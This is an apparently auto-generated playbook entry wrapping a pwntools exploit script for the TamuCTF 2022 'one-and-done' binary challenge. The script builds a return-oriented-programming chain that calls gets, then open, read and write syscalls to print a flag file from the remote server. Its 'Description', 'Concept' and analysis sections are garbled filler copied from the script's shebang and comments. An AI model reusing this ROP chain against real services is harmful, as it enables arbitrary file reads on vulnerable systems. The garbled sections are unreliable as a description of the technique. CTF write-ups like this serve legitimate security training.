# working.exploit

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-5E4DF175292368DB`
> Repository: nobodyisnobody/write-ups
> Original path: TamuCTF.2022/pwn/one-and-done/working.exploit.py
> Source: https://github.com/nobodyisnobody/write-ups/blob/b9cec85168dd73a9e9329b44420024c64f48b8c1/TamuCTF.2022/pwn/one-and-done/working.exploit.py
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `general`
**Platform:** TamuCTF.2022
**Difficulty:** 

## Description

!/usr/bin/env python -*- coding: utf-8 -*- change -l0 to -l1 for more gadgets

## Concept

!/usr/bin/env python -*- coding: utf-8 -*- change -l0 to -l1 for more gadgets

## Objective

Use the documented working.exploit script when the same challenge pattern appears.

## Validation Notes

Script was parsed but not executed. Dynamic validation requires an authorized challenge environment.

## Indicators

- working.exploit
- binary_exploitation
- Python

## Tools

python, pwntools

## Phases

### analysis: Review the documented script

!/usr/bin/env python -*- coding: utf-8 -*- change -l0 to -l1 for more gadgets

**Expected:** The script's inputs and assumptions match the target.

### exploitation: working.exploit

Run the documented working.exploit script with challenge-specific values.

```python
#!/usr/bin/env python
# -*- coding: utf-8 -*-
from pwn import *

context.update(arch="amd64", os="linux")

# change -l0 to -l1 for more gadgets
def one_gadget(filename, base_addr=0):
  return [(int(i)+base_addr) for i in subprocess.check_output(['one_gadget', '--raw', '-l0', filename]).decode().split(' ')]

exe = ELF('./one-and-done')

host, port = "{target_ip}", "30674"

p = remote("tamuctf.com", 443, ssl=True, sni="one-and-done")

pop_rdi = 0x0000000000401793 # pop rdi ; ret
pop_rsi = 0x0000000000401713 # pop rsi ; ret
pop_rdx = 0x0000000000401f31 # pop rdx ; ret
pop_rax = 0x000000000040100b # pop rax ; ret
syscall = 0x0000000000401ab2 # syscall; ret;
ret = 0x000000000040100c # ret

bss =0x404a00
payload = p64(ret)*37
payload += p64(pop_rdi)+p64(bss)+p64(exe.sym['gets'])+p64(pop_rdi)+p64(bss)+p64(pop_rsi)+p64(0)+p64(pop_rax)+p64(2)+p64(syscall)
payload += p64(pop_rdi)+p64(3)+p64(pop_rsi)+p64(bss)+p64(pop_rdx)+p64(0x100)+p64(pop_rax)+p64(0)+p64(syscall)
payload += p64(pop_rdi)+p64(1)+p64(pop_rsi)+p64(bss)+p64(pop_rdx)+p64(0x100)+p64(pop_rax)+p64(1)+p64(syscall)
payload += p64(pop_rax)+p64(60)+p64(syscall)

p.sendlineafter('pls\n',payload)

p.sendline('/pwn/flag.txt')

p.interactive()
```

**Expected:** The script produces the documented output or exploit result.

## Source

- Repository: `nobodyisnobody/write-ups`
- Path: `TamuCTF.2022/pwn/one-and-done/working.exploit.py`
- Commit: `b9cec85168dd73a9e9329b44420024c64f48b8c1`
- URL: https://github.com/nobodyisnobody/write-ups/blob/b9cec85168dd73a9e9329b44420024c64f48b8c1/TamuCTF.2022/pwn/one-and-done/working.exploit.py

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
